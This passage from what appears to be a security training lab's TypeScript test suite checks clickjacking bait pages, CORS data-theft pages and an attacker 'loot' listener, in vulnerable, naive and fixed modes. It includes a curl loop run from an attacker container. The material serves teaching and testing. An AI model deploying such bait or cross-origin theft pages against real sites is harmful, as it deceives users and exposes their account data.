    assert.equal((await get(path)).status, 404, path);
  }
  assert.equal((await get("/loot/oob/vulnerable", { method: "POST", body: "" })).status, 404, "no POST");
});

test("the public listener has no view", async () => {
  const r = await inAttacker(["for m in vulnerable naive fixed; do curl -s -m 5 -o /dev/null -w '%{http_code} ' http://198.51.100.20:8000/loot/oob/$m; done"]);
  assert.equal(r.stdout.trim(), "404 404 404", r.stdout + r.stderr);
});

// ---- A05: the prize game (clickjacking) and the refund check (CORS) ----------------------------

const PORTAL = ORIGINS.portal;
const PRIZE: Record<string, string> = { prize: "account/sharing/requests", "prize-reveal": "account/sharing/requests", "prize-overview": "overview", "prize-overview-reveal": "overview" };

for (const mode of ["vulnerable", "naive", "fixed"]) {
  test(`A05: each prize page renders for ${mode}, framing the clickjacking portal page of that mode`, async () => {
    for (const [page, path] of Object.entries(PRIZE)) {
      const res = await get(`/csrf/${page}/${mode}`);
      assert.equal(res.status, 200, page);
      assert.equal(res.headers.get("content-type"), "text/html; charset=utf-8", page);
      const csp = res.headers.get("content-security-policy") ?? "";
      assert.match(csp, new RegExp(`frame-src 'self' ${PORTAL.replace(/[.:/]/g, "\\$&")}`), `${page}: may frame the portal`);
      assert.doesNotMatch(csp, /connect-src/, `${page}: no connect-src`);
      const html = await res.text();
      assert.ok(html.includes(`src="${PORTAL}/v/clickjacking/${mode}/${path}"`), `${page}/${mode} frames ${path}`);
      assert.ok(html.includes(`data-presenter-origin="${ORIGINS.presenter}"`), page);
      assert.ok(html.includes('<button id="bait" type="button">Claim your prize</button>'), page);
      assert.doesNotMatch(html, /\{\{|secret-scan/, page);
    }
  });

  test(`A05: each refund-check page renders for ${mode}, calling the CORS lesson's account API, with connect-src to the portal`, async () => {
    for (const [page, preflight] of [["cors-account", "yes"], ["cors-account-simple", "no"]] as const) {
      const res = await get(`/csrf/${page}/${mode}`);
      assert.equal(res.status, 200, page);
      const csp = res.headers.get("content-security-policy") ?? "";
      assert.match(csp, new RegExp(`; base-uri 'none'; connect-src 'self' ${PORTAL.replace(/[.:/]/g, "\\$&")}(?:,|$)`), `${page}: connect-src`);
      const html = await res.text();
      assert.ok(html.includes(`<main data-api="${PORTAL}/v/cors-reflect-origin/${mode}/api/account" data-mode="${mode}" data-preflight="${preflight}">`), `${page}/${mode}`);
      assert.doesNotMatch(html, /\{\{|secret-scan/, page);
    }
  });
}

test("A05: /pages/cors.js and /pages/clickjack.css are served with their content types", async () => {
  const js = await get("/pages/cors.js");
  assert.equal(js.status, 200);
  assert.equal(js.headers.get("content-type"), "text/javascript; charset=utf-8");
  assert.match(await js.text(), /sendBeacon/);
  const css = await get("/pages/clickjack.css");
  assert.equal(css.status, 200);
  assert.equal(css.headers.get("content-type"), "text/css; charset=utf-8");
  assert.match(await css.text(), /\.window \{/);
});

test("A05: the new pages keep the collector's /csrf/ framing rule: the presenter, and only the presenter", async () => {
  for (const page of ["prize", "prize-overview-reveal", "cors-account"]) {
    const res = await get(`/csrf/${page}/vulnerable`);
    const csp = res.headers.get("content-security-policy") ?? "";
    assert.match(csp, new RegExp(`frame-ancestors ${ORIGINS.presenter.replace(/[.:/]/g, "\\$&")}(?:;|,|$)`), page);
  }
});
